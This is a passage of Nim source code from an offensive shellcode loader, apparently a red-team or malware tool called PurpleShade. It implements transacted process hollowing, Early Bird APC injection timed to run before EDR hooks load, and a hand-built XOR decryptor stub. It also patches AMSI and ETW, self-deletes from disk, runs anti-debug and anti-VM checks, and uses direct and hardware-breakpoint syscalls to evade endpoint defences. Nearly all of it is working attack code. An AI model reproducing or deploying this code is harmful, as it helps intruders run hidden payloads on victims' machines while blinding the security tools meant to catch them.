        copyMem(addr e_lfanew, addr peData[0x3c], 4)
        var entrypointRva: uint32
        copyMem(addr entrypointRva, addr peData[cast[int](e_lfanew + 0x28)], 4)
        var entrypointAddress = cast[PVOID](cast[uint64](imageBaseAddress) + entrypointRva)

        when defined(VERBOSE):
          echo &"[+] Entry point: {cast[uint64](entrypointAddress):#x}"

        # Step 7: Write stub to entry point (RW → write → RX)
        var protectAddress = entrypointAddress
        var stubLength = cast[SIZE_T](stubData.len)
        var oldProtect: ULONG

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(pi.hProcess, addr protectAddress, addr stubLength,
                                          PAGE_READWRITE, addr oldProtect)
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory (RW) failed: {status:#x}"
            return false

          status = NtWriteVirtualMemory(pi.hProcess, entrypointAddress,
                                        unsafeAddr stubData[0], stubData.len, addr nBytes)
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtWriteVirtualMemory (stub) failed: {status:#x}"
            return false

          protectAddress = entrypointAddress
          stubLength = cast[SIZE_T](stubData.len)
          status = NtProtectVirtualMemory(pi.hProcess, addr protectAddress, addr stubLength,
                                          PAGE_EXECUTE_READ, addr oldProtect)
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory (RX) failed: {status:#x}"
            return false
        else:
          var tmpProt: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, stubData.len,
                             PAGE_READWRITE, addr tmpProt) == 0:
            return false
          if WriteProcessMemory(pi.hProcess, entrypointAddress,
                               unsafeAddr stubData[0], stubData.len, addr nBytes) == 0:
            return false
          if VirtualProtectEx(pi.hProcess, entrypointAddress, stubData.len,
                             PAGE_EXECUTE_READ, addr tmpProt) == 0:
            return false

        when defined(VERBOSE):
          echo "[+] Transacted Hollowing + Caro-Inline complete"
          echo &"[*] Stub at entry point: {cast[uint64](entrypointAddress):#x}"
          echo &"[*] Encrypted payload at: {cast[uint64](payloadAddr):#x}"

        return true


    # ═══════════════════════════════════════════════════════════
    # TRANSACTED HOLLOWING + CARO-KANN (static decryptprotect.bin)
    # ═══════════════════════════════════════════════════════════
    when USE_CARO_KANN:
      proc transactedHollowCaroKann*(pi: PROCESS_INFORMATION, encryptedShellcode: seq[byte],
                                      xorKey: uint32): bool =
        ## Transacted Hollowing + static Caro-Kann: egg-patched decryptor stub
        ## Shellcode is pre-encrypted by caller. Static stub from decryptprotect.bin.

        when defined(VERBOSE):
          echo "[*] Starting Transacted Hollowing + Caro-Kann (static stub)"
          echo &"[*] Target process: PID {pi.dwProcessId}"

        var
          nBytes: SIZE_T
          tmp: ULONG
          status: NTSTATUS

        # Step 1: Allocate RW memory in target for encrypted shellcode
        var shellcodeAddr: PVOID = nil
        var shellcodeSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtAllocateVirtualMemory(
            pi.hProcess, addr shellcodeAddr, 0, addr shellcodeSize,
            MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory (shellcode) failed: {status:#x}"
            return false
        else:
          shellcodeAddr = VirtualAllocEx(pi.hProcess, nil, shellcodeSize,
                                         MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
          if shellcodeAddr == nil:
            return false

        when defined(VERBOSE):
          echo &"[+] Allocated RW memory at: {cast[uint64](shellcodeAddr):#x}"

        # Step 2: Write encrypted shellcode
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtWriteVirtualMemory(
            pi.hProcess, shellcodeAddr,
            unsafeAddr encryptedShellcode[0],
            encryptedShellcode.len, addr nBytes
          )
          if status != 0: return false
        else:
          if WriteProcessMemory(pi.hProcess, shellcodeAddr,
                               unsafeAddr encryptedShellcode[0],
                               encryptedShellcode.len, addr nBytes) == 0:
            return false

        when defined(VERBOSE):
          echo &"[+] Wrote {nBytes} bytes encrypted shellcode"

        # Step 3: Load and patch decryptor stub
        const STUB_PATH = "decryptprotect.bin"
        var stubData: seq[byte]
        try:
          let stubContent = readFile(STUB_PATH)
          stubData = newSeq[byte](stubContent.len)
          for i in 0..<stubContent.len:
            stubData[i] = cast[byte](stubContent[i])
        except:
          when defined(VERBOSE):
            echo "[!] Failed to load decryptprotect.bin"
          return false

        # Egg 1: 0x88 x 6 → shellcode address
        for i in 0..<(stubData.len - 5):
          if stubData[i] == 0x88 and stubData[i+1] == 0x88 and stubData[i+2] == 0x88 and
             stubData[i+3] == 0x88 and stubData[i+4] == 0x88 and stubData[i+5] == 0x88:
            copyMem(unsafeAddr stubData[i], unsafeAddr shellcodeAddr, 8)
            break

        # Egg 2: 0x49 0xBA [0x00 x 8] 0x41 0xFF 0xE2 → jump address
        for i in 0..<(stubData.len - 12):
          if stubData[i] == 0x49 and stubData[i+1] == 0xBA and
             stubData[i+2] == 0x00 and stubData[i+3] == 0x00 and stubData[i+4] == 0x00 and
             stubData[i+5] == 0x00 and stubData[i+6] == 0x00 and stubData[i+7] == 0x00 and
             stubData[i+8] == 0x00 and stubData[i+9] == 0x00 and
             stubData[i+10] == 0x41 and stubData[i+11] == 0xFF and stubData[i+12] == 0xE2:
            copyMem(unsafeAddr stubData[i + 2], unsafeAddr shellcodeAddr, 8)
            break

        # Egg 3: 0xDE 0xAD 0x10 0xAF → shellcode size
        for i in 0..<(stubData.len - 3):
          if stubData[i] == 0xDE and stubData[i+1] == 0xAD and
             stubData[i+2] == 0x10 and stubData[i+3] == 0xAF:
            var size32: uint32 = cast[uint32](encryptedShellcode.len)
            copyMem(unsafeAddr stubData[i], unsafeAddr size32, 4)
            break

        # Egg 4: 0x14 0xFF 0x13 0xDE → XOR key
        for i in 0..<(stubData.len - 3):
          if stubData[i] == 0x14 and stubData[i+1] == 0xFF and
             stubData[i+2] == 0x13 and stubData[i+3] == 0xDE:
            var key32: uint32 = xorKey
            copyMem(unsafeAddr stubData[i], unsafeAddr key32, 4)
            break

        when defined(VERBOSE):
          echo &"[+] Patched stub ({stubData.len} bytes) with eggs"

        # Step 4: PEB parsing — find entry point
        var bi: PROCESS_BASIC_INFORMATION

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtQueryInformationProcess(
            pi.hProcess, 0, addr bi, cast[ULONG](sizeof(bi)), addr tmp)
          if status != 0: return false
        else:
          when defined(iatHashing):
            let pNtQIP = cast[TNtQueryInformationProcess](getNtQueryInformationProcess())
          else:
            let pNtQIP = cast[TNtQueryInformationProcess](
              GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess"))
          if pNtQIP == nil: return false
          status = pNtQIP(pi.hProcess, 0, addr bi, cast[ULONG](sizeof(bi)), addr tmp)
          if status != 0: return false

        var imageBaseBytes: array[8, byte]
        var ptrImageBase = cast[PVOID](cast[int64](bi.PebBaseAddress) + 0x10)
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtReadVirtualMemory(pi.hProcess, ptrImageBase, addr imageBaseBytes, sizeof(PVOID), addr nBytes)
          if status != 0: return false
        else:
          if ReadProcessMemory(pi.hProcess, ptrImageBase, addr imageBaseBytes, sizeof(PVOID), addr nBytes) == 0:
            return false

        var imageBaseAddress = cast[PVOID](cast[int64](imageBaseBytes))

        var peData: array[0x200, byte]
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtReadVirtualMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes)
          if status != 0: return false
        else:
          if ReadProcessMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes) == 0:
            return false

        var e_lfanew: uint32
        copyMem(addr e_lfanew, addr peData[0x3c], 4)
        var entrypointRva: uint32
        copyMem(addr entrypointRva, addr peData[cast[int](e_lfanew + 0x28)], 4)
        var entrypointAddress = cast[PVOID](cast[uint64](imageBaseAddress) + entrypointRva)

        when defined(VERBOSE):
          echo &"[+] Entry point: {cast[uint64](entrypointAddress):#x}"

        # Step 5: Write stub to entry point (RW → write → RX)
        var protectAddress = entrypointAddress
        var stubLength = cast[SIZE_T](stubData.len)
        var oldProtect: ULONG

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(pi.hProcess, addr protectAddress, addr stubLength,
                                          PAGE_READWRITE, addr oldProtect)
          if status != 0: return false
          status = NtWriteVirtualMemory(pi.hProcess, entrypointAddress,
                                        unsafeAddr stubData[0], stubData.len, addr nBytes)
          if status != 0: return false
          protectAddress = entrypointAddress
          stubLength = cast[SIZE_T](stubData.len)
          status = NtProtectVirtualMemory(pi.hProcess, addr protectAddress, addr stubLength,
                                          PAGE_EXECUTE_READ, addr oldProtect)
          if status != 0: return false
        else:
          var tmpProt: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, stubData.len,
                             PAGE_READWRITE, addr tmpProt) == 0: return false
          if WriteProcessMemory(pi.hProcess, entrypointAddress,
                               unsafeAddr stubData[0], stubData.len, addr nBytes) == 0: return false
          if VirtualProtectEx(pi.hProcess, entrypointAddress, stubData.len,
                             PAGE_EXECUTE_READ, addr tmpProt) == 0: return false

        when defined(VERBOSE):
          echo "[+] Transacted Hollowing + Caro-Kann complete"
          echo &"[*] Stub at entry point, encrypted shellcode at: {cast[uint64](shellcodeAddr):#x}"

        return true


#═══════════════════════════════════════════════════════════════
# EARLY BIRD APC INJECTION
#═══════════════════════════════════════════════════════════════
# Classic pre-EDR injection: spawn target suspended, queue a user
# APC on its main thread, then resume. When the thread hits its
# first alertable wait inside LdrpInitialize → NtTestAlert, the
# APC fires BEFORE most EDR DLLs finish installing user-mode
# hooks. Shellcode therefore runs before meaningful EDR telemetry.
#
# How it works:
#  1. Allocate RW memory in the suspended child process
#  2. Write shellcode into the remote allocation
#  3. Flip protection to RX
#  4. NtQueueApcThread(hThread, shellcodeAddr, NULL, NULL, NULL)
#  5. NtResumeThread — APC fires on first NtTestAlert during
#     LdrpInitialize, before EDR DllMain callbacks complete
#
# Notes:
#  - Shellcode must be position-independent. It receives three
#    NULL APC args (ApcRoutine signature), which is standard for
#    loader payloads.
#  - No CFG-disable attribute required. Early Bird uses the
#    normal KiUserApcDispatcher path, which CFG allows.
#  - Receives hProcess/hThread from execution.nim so PPID spoofing
#    and BNDM (via spawn_attrs.spawnSuspended) are transparently
#    supported.
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_EARLY_BIRD:

    proc earlyBirdInject(hProcess: HANDLE, hThread: HANDLE, shellcode: openArray[byte]): bool =
      ## Early Bird APC injection orchestration.
      ## Allocates + writes + protects shellcode in the suspended child,
      ## queues a user APC on the main thread, then resumes it.
      if shellcode.len == 0:
        when defined(VERBOSE):
          echo "[!] Early Bird: empty shellcode"
        return false

      var remoteAddr: pointer = nil

      # Step 1: Allocate RW memory in remote process for shellcode
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var baseAddr: PVOID = nil
        var regionSize: SIZE_T = cast[SIZE_T](shellcode.len)

        let allocStatus = NtAllocateVirtualMemory(
          hProcess,
          addr baseAddr,
          0,
          addr regionSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if allocStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {allocStatus:#x}"
          return false

        remoteAddr = baseAddr
        when defined(VERBOSE):
          echo &"[+] NtAllocateVirtualMemory: {cast[uint](remoteAddr).toHex} ({shellcode.len} bytes)"
      else:
        remoteAddr = VirtualAllocEx(
          hProcess, nil, shellcode.len, MEM_RESERVE or MEM_COMMIT, PAGE_READWRITE
        )
        if remoteAddr == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx failed: {GetLastError().toHex}"
          return false

        when defined(VERBOSE):
          echo &"[+] VirtualAllocEx: {cast[uint](remoteAddr).toHex} ({shellcode.len} bytes)"

      # Step 2: Write shellcode into the remote allocation
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var bytesWritten: SIZE_T
        let writeStatus = NtWriteVirtualMemory(
          hProcess,
          cast[PVOID](remoteAddr),
          unsafeAddr shellcode[0],
          cast[SIZE_T](shellcode.len),
          addr bytesWritten
        )
        if writeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtWriteVirtualMemory failed: {writeStatus:#x}"
          return false
      else:
        if WriteProcessMemory(
          hProcess,
          cast[LPVOID](remoteAddr),
          unsafeAddr shellcode[0],
          shellcode.len,
          nil,
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo &"[+] Wrote shellcode to remote process ({shellcode.len} bytes)"

      # Step 3: Flip protection RW → RX
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        var protectBase: PVOID = cast[PVOID](remoteAddr)
        var protectSize: SIZE_T = cast[SIZE_T](shellcode.len)
        var oldProtect: ULONG = 0
        let protectStatus = NtProtectVirtualMemory(
          hProcess,
          addr protectBase,
          addr protectSize,
          PAGE_EXECUTE_READ,
          addr oldProtect
        )
        if protectStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtProtectVirtualMemory failed: {protectStatus:#x}"
          return false
      else:
        var oldProtectWinapi: DWORD = 0
        if VirtualProtectEx(
          hProcess,
          cast[LPVOID](remoteAddr),
          shellcode.len,
          PAGE_EXECUTE_READ,
          addr oldProtectWinapi
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx failed: {GetLastError().toHex}"
          return false

      # Step 4: Queue user APC — shellcode is the APC routine
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let apcStatus = NtQueueApcThread(
          hThread,
          cast[PVOID](remoteAddr),
          nil, nil, nil
        )
        if apcStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtQueueApcThread failed: {apcStatus:#x}"
          return false
      else:
        if QueueUserAPC(
          cast[PAPCFUNC](remoteAddr),
          hThread,
          cast[ULONG_PTR](0)
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] QueueUserAPC failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo &"[+] APC queued at {cast[uint](remoteAddr).toHex}"

      # Step 5: Resume thread — APC fires during LdrpInitialize's NtTestAlert,
      # before EDR DllMain telemetry completes
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let resumeStatus = NtResumeThread(hThread, nil)
        if resumeStatus != 0:
          when defined(VERBOSE):
            echo &"[!] NtResumeThread failed: {resumeStatus:#x}"
          return false
      else:
        if ResumeThread(hThread) == cast[DWORD](-1):
          when defined(VERBOSE):
            echo &"[!] ResumeThread failed: {GetLastError().toHex}"
          return false

      when defined(VERBOSE):
        echo "[+] Early Bird injection complete — shellcode executes before EDR hooks install"

      return true

    #═══════════════════════════════════════════════════════════════
    # EARLY BIRD + CARO-KANN (external, egg-patched static stub)
    #═══════════════════════════════════════════════════════════════
    when USE_CARO_KANN:
      proc buildEarlyBirdCaroKannStub(shellcodeLen: uint32, xorKey: uint32,
                                      sleepMs: uint32): seq[byte] =
        ## Stub structure (runs as APC routine in remote process):
        ##   1. Stack align + shadow space
        ##   2. Sleep(sleepMs)         — memory scan evasion
        ##   3. XOR decrypt shellcode in-place (byte-wise, rotating key)
        ##   4. jmp <decrypted_shellcode>
        ## Eggs:
        ##   0x1111111111111111 — Sleep address (kernel32)
        ##   0x2222222222222222 — encrypted shellcode remote address
        ##   0x3333333333333333 — decrypted shellcode remote address (same as 0x22)
        var stub = newSeq[byte](128)
        var pos = 0

        # sub rsp, 28h (shadow space + alignment)
        stub[pos] = 0x48; inc pos
        stub[pos] = 0x83; inc pos
        stub[pos] = 0xEC; inc pos
        stub[pos] = 0x28; inc pos

        # mov rcx, sleepMs
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xC7; inc pos
        stub[pos] = 0xC1; inc pos
        stub[pos] = byte(sleepMs and 0xFF); inc pos
        stub[pos] = byte((sleepMs shr 8) and 0xFF); inc pos
        stub[pos] = byte((sleepMs shr 16) and 0xFF); inc pos
        stub[pos] = byte((sleepMs shr 24) and 0xFF); inc pos

        # mov rax, <Sleep_addr> — EGG1 (0x11 × 8)
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xB8; inc pos
        for _ in 0 ..< 8:
          stub[pos] = 0x11; inc pos
        # call rax
        stub[pos] = 0xFF; inc pos
        stub[pos] = 0xD0; inc pos

        # add rsp, 28h
        stub[pos] = 0x48; inc pos
        stub[pos] = 0x83; inc pos
        stub[pos] = 0xC4; inc pos
        stub[pos] = 0x28; inc pos

        # mov rdi, <encrypted_shellcode_addr> — EGG2 (0x22 × 8)
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xBF; inc pos
        for _ in 0 ..< 8:
          stub[pos] = 0x22; inc pos

        # mov rcx, shellcodeLen
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xC7; inc pos
        stub[pos] = 0xC1; inc pos
        stub[pos] = byte(shellcodeLen and 0xFF); inc pos
        stub[pos] = byte((shellcodeLen shr 8) and 0xFF); inc pos
        stub[pos] = byte((shellcodeLen shr 16) and 0xFF); inc pos
        stub[pos] = byte((shellcodeLen shr 24) and 0xFF); inc pos

        # mov eax, xorKey
        stub[pos] = 0xB8; inc pos
        stub[pos] = byte(xorKey and 0xFF); inc pos
        stub[pos] = byte((xorKey shr 8) and 0xFF); inc pos
        stub[pos] = byte((xorKey shr 16) and 0xFF); inc pos
        stub[pos] = byte((xorKey shr 24) and 0xFF); inc pos

        # xor byte [rdi], al
        stub[pos] = 0x30; inc pos
        stub[pos] = 0x07; inc pos
        # ror eax, 8
        stub[pos] = 0xC1; inc pos
        stub[pos] = 0xC8; inc pos
        stub[pos] = 0x08; inc pos
        # inc rdi
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xFF; inc pos
        stub[pos] = 0xC7; inc pos
        # dec rcx
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xFF; inc pos
        stub[pos] = 0xC9; inc pos
        # jnz xor_loop (back 13 bytes)
        stub[pos] = 0x75; inc pos
        stub[pos] = 0xF3; inc pos

        # mov rax, <shellcode_addr> — EGG3 (0x33 × 8)
        stub[pos] = 0x48; inc pos
        stub[pos] = 0xB8; inc pos
        for _ in 0 ..< 8:
          stub[pos] = 0x33; inc pos

        # jmp rax (one-way jump; shellcode owns the thread)
        stub[pos] = 0xFF; inc pos
        stub[pos] = 0xE0; inc pos

        stub.setLen(pos)
        return stub

      proc patchEarlyBirdStub(stub: var seq[byte], sleepAddr: uint64,
                              encAddr: uint64) =
        ## Patch EGG1/2/3 placeholders with runtime addresses
        template patchQword(marker: byte, value: uint64) =
          for i in 0 ..< stub.len - 7:
            if stub[i] == marker and stub[i+1] == marker and
               stub[i+2] == marker and stub[i+3] == marker and
               stub[i+4] == marker and stub[i+5] == marker and
               stub[i+6] == marker and stub[i+7] == marker:
              stub[i+0] = byte(value and 0xFF)
              stub[i+1] = byte((value shr 8) and 0xFF)
              stub[i+2] = byte((value shr 16) and 0xFF)
              stub[i+3] = byte((value shr 24) and 0xFF)
              stub[i+4] = byte((value shr 32) and 0xFF)
              stub[i+5] = byte((value shr 40) and 0xFF)
              stub[i+6] = byte((value shr 48) and 0xFF)
              stub[i+7] = byte((value shr 56) and 0xFF)
              break
        patchQword(0x11'u8, sleepAddr)
        patchQword(0x22'u8, encAddr)
        patchQword(0x33'u8, encAddr)  # shellcode decrypts in-place

    #═══════════════════════════════════════════════════════════════
    # EARLY BIRD + CARO-KANN (external, egg-patched static stub)
    #═══════════════════════════════════════════════════════════════
    when USE_CARO_KANN:
      proc earlyBirdInjectCaro(hProcess: HANDLE, hThread: HANDLE,
                               shellcode: openArray[byte], sleepMs: uint32): bool =
        ## Caro-Kann-protected Early Bird injection. Encrypts shellcode, writes
        ## it + a decryptor stub into the remote process, queues the stub as
        ## an APC on the suspended main thread. On resume, stub sleeps,
        ## decrypts, and jumps into the shellcode.
        if shellcode.len == 0:
          when defined(VERBOSE):
            echo "[!] Early Bird + Caro-Kann: empty shellcode"
          return false

        randomize()
        let xorKey = cast[uint32](rand(high(int)))
        let scSeq = @shellcode

        # Byte-wise rotating XOR matches buildEarlyBirdCaroKannStub's decryptor
        var encryptedSc = newSeq[byte](scSeq.len)
        let k0 = byte(xorKey and 0xFF)
        let k1 = byte((xorKey shr 8) and 0xFF)
        let k2 = byte((xorKey shr 16) and 0xFF)
        let k3 = byte((xorKey shr 24) and 0xFF)
        for i in 0 ..< scSeq.len:
          let kb =
            case i mod 4:
            of 0: k0
            of 1: k1
            of 2: k2
            else: k3
          encryptedSc[i] = scSeq[i] xor kb

        when defined(VERBOSE):
          echo &"[+] Caro encryption: {encryptedSc.len} bytes (XOR key: 0x{xorKey:08X})"

        # Step 1: Allocate RW in remote for encrypted shellcode
        let remoteScAddr = VirtualAllocEx(
          hProcess, nil, encryptedSc.len,
          MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE
        )
        if remoteScAddr == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx (shellcode) failed: {GetLastError().toHex}"
          return false

        # Step 2: Write encrypted shellcode
        if WriteProcessMemory(
          hProcess, cast[LPVOID](remoteScAddr),
          unsafeAddr encryptedSc[0], encryptedSc.len, nil
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (shellcode) failed: {GetLastError().toHex}"
          return false

        # Pre-flip shellcode region to RWX. The egg-patched static stub
        # decrypts in-place and jumps directly into the region, so it must
        # be executable before the jump fires.
        var oldProtectSc: DWORD = 0
        if VirtualProtectEx(
          hProcess, cast[LPVOID](remoteScAddr),
          encryptedSc.len, PAGE_EXECUTE_READWRITE, addr oldProtectSc
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx (shellcode RWX) failed: {GetLastError().toHex}"
          return false

        # Step 3: Build egg-patched static decryptor stub
        var stub = buildEarlyBirdCaroKannStub(
          cast[uint32](encryptedSc.len), xorKey, sleepMs
        )
        let sleepAddr64 = cast[uint64](
          GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep")
        )
        let encAddr64 = cast[uint64](remoteScAddr)
        patchEarlyBirdStub(stub, sleepAddr64, encAddr64)

        when defined(VERBOSE):
          echo &"[+] Built Caro stub: {stub.len} bytes"

        # Step 4: Allocate RW in remote for stub, write, then flip to RX
        let remoteStubAddr = VirtualAllocEx(
          hProcess, nil, stub.len,
          MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE
        )
        if remoteStubAddr == nil:
          when defined(VERBOSE):
            echo &"[!] VirtualAllocEx (stub) failed: {GetLastError().toHex}"
          return false

        if WriteProcessMemory(
          hProcess, cast[LPVOID](remoteStubAddr),
          unsafeAddr stub[0], stub.len, nil
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] WriteProcessMemory (stub) failed: {GetLastError().toHex}"
          return false

        var oldProtect: DWORD = 0
        if VirtualProtectEx(
          hProcess, cast[LPVOID](remoteStubAddr),
          stub.len, PAGE_EXECUTE_READ, addr oldProtect
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtectEx (stub) failed: {GetLastError().toHex}"
          return false

        # Step 5: Queue APC pointing to the stub
        if QueueUserAPC(
          cast[PAPCFUNC](remoteStubAddr), hThread, cast[ULONG_PTR](0)
        ) == 0:
          when defined(VERBOSE):
            echo &"[!] QueueUserAPC failed: {GetLastError().toHex}"
          return false

        when defined(VERBOSE):
          echo &"[+] APC queued at stub {cast[uint](remoteStubAddr).toHex}"

        # Step 6: Resume thread — APC fires during LdrpInitialize, stub
        # sleeps, decrypts shellcode, and jumps into it.
        if ResumeThread(hThread) == cast[DWORD](-1):
          when defined(VERBOSE):
            echo &"[!] ResumeThread failed: {GetLastError().toHex}"
          return false

        when defined(VERBOSE):
          echo "[+] Early Bird + Caro injection complete"

        return true


# PAYLOAD EXECUTION (Loader Mode)
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  proc executePayload() =
    when defined(VERBOSE):
      echo &"[*] PurpleShade Loader - {WATERMARK}"
      when defined(stringEncrypt):
        echo "[*] String encryption: ENABLED (compile-time XOR)"

    # Self-delete from disk via ADS rename trick (runs while process stays alive)
    when USE_SELF_DELETE:
      block selfDelete:
        when defined(VERBOSE):
          echo "[*] Performing self-deletion via ADS rename"

        # Extended rename info with enough room for ":junk" (winim's FILE_RENAME_INFO has array[1])
        type RenameInfoBuf {.pure.} = object
          ReplaceIfExists: BOOLEAN
          RootDirectory: HANDLE
          FileNameLength: DWORD
          FileName: array[8, WCHAR]  # enough for ":junk\0"

        var pathBuf: array[MAX_PATH, WCHAR]
        let pathLen = GetModuleFileNameW(cast[HMODULE](0), cast[LPWSTR](addr pathBuf[0]), MAX_PATH)
        if pathLen == 0:
          when defined(VERBOSE): echo "[!] GetModuleFileNameW failed - skipping self-delete"
          break selfDelete

        # Open the file with DELETE access (file stays open so process continues)
        let hFile = CreateFileW(
          cast[LPCWSTR](addr pathBuf[0]),
          DELETE or SYNCHRONIZE,
          FILE_SHARE_READ or FILE_SHARE_WRITE or FILE_SHARE_DELETE,
          nil, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, cast[HANDLE](0)
        )
        if hFile == INVALID_HANDLE_VALUE:
          when defined(VERBOSE): echo "[!] Failed to open self for deletion - skipping"
          break selfDelete

        # Rename :$DATA stream to :junk (file becomes inaccessible from disk)
        var renameInfo: RenameInfoBuf
        renameInfo.ReplaceIfExists = 0
        renameInfo.RootDirectory = cast[HANDLE](0)
        let streamName = ":junk"
        for i in 0..<streamName.len:
          renameInfo.FileName[i] = WCHAR(streamName[i].ord)
        renameInfo.FileNameLength = DWORD(streamName.len * 2)
        discard SetFileInformationByHandle(hFile, fileRenameInfo,
          cast[LPVOID](addr renameInfo), DWORD(sizeof(RenameInfoBuf)))

        # Mark file for deletion on close
        var dispInfo: FILE_DISPOSITION_INFO
        dispInfo.DeleteFile = 1
        discard SetFileInformationByHandle(hFile, fileDispositionInfo,
          cast[LPVOID](addr dispInfo), DWORD(sizeof(FILE_DISPOSITION_INFO)))

        discard CloseHandle(hFile)
        when defined(VERBOSE):
          echo "[+] Self-deletion complete - file removed from disk"

    # Initialize API hashing (runtime API resolution)
    when USE_IAT_HASHING:
      initApiHashing()
      when defined(VERBOSE):
        echo "[+] API hashing initialized - IAT is clean"

    # Check guardrails
    when USE_GUARDRAILS:
      if not checkGuardrails():
        when defined(VERBOSE):
          echo "[!] Guardrail check failed"
        quit(1)

    # Check kill date
    when USE_KILL_DATE:
      if not checkKillDate():
        when defined(VERBOSE):
          echo "[!] Kill date exceeded"
        quit(1)

    # Anti-debug checks
    when USE_ANTI_DEBUG:
      if checkDebugger():
        when defined(VERBOSE):
          echo "[!] Debugger detected - exiting"
        quit(1)

    # Anti-VM checks
    when USE_ANTI_VM:
      if checkVirtualMachine():
        when defined(VERBOSE):
          echo "[!] Virtual machine detected - exiting"
        quit(1)

    # Execution delay
    when EXECUTION_DELAY > 0:
      when defined(VERBOSE):
        echo &"[*] Delaying {EXECUTION_DELAY}ms..."
      when USE_API_HAMMER:
        obfuscatedSleep(DWORD(EXECUTION_DELAY))
      else:
        Sleep(DWORD(EXECUTION_DELAY))

    # Patch AMSI
    when USE_AMSI_BYPASS:
      discard patchAmsi()

    # Patch ETW (basic - EtwEventWrite)
    when USE_ETW_BYPASS:
      discard patchEtw()

    # Patch ETW Extended (EtwEventWriteFull)
    when USE_ETW_FULL_PATCH:
      discard patchEtwFull()

    # Patch ETW TI (NtTraceEvent + EtwNotificationRegister)
    when USE_ETW_TI_DISABLE:
      discard patchNtTraceEvent()
      discard patchEtwNotificationRegister()

    # Patch ETW Trace functions (EtwEventWriteEx + EtwEventWriteTransfer)
    when USE_TRACE_BLIND:
      discard patchEtwEventWriteEx()
      discard patchEtwEventWriteTransfer()

    # Initialize syscalls
    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      when defined(VERBOSE):
        when USE_HWBP_SYSCALLS:
          echo "[*] Using HWBP syscalls (Hardware Breakpoints - no syscall in code)"
        elif USE_DIRECT_SYSCALLS:
          echo "[*] Using DIRECT syscalls (Hell's Gate)"
        elif USE_INDIRECT_SYSCALLS:
          echo "[*] Using INDIRECT syscalls (Halo's Gate)"
      initSyscalls()
      when defined(VERBOSE):
        echo &"[+] Initialized {len(syscallTable)} syscalls"

      # Hook exception dispatcher for early exception handling (if enabled)
      when USE_EXCEPTION_DISPATCHER:
        when defined(VERBOSE):
          echo "[*] Hooking exception dispatcher (KiUserExceptionDispatcher bypass)"
        if not hookExceptionDispatcher():
          when defined(VERBOSE):
            echo "[!] Failed to hook exception dispatcher - continuing without it"
        else:
          when defined(VERBOSE):
            echo "[+] Exception dispatcher hooked - hardware breakpoints will bypass EDR hooks"

          # Set hardware breakpoints on commonly hooked syscalls
          for syscallName in ["NtAllocateVirtualMemory", "NtProtectVirtualMemory", "NtWriteVirtualMemory", "NtCreateThreadEx"]:
            if syscallTable.hasKey(syscallName):
              discard enableExceptionDispatcherForSyscall(syscallName)

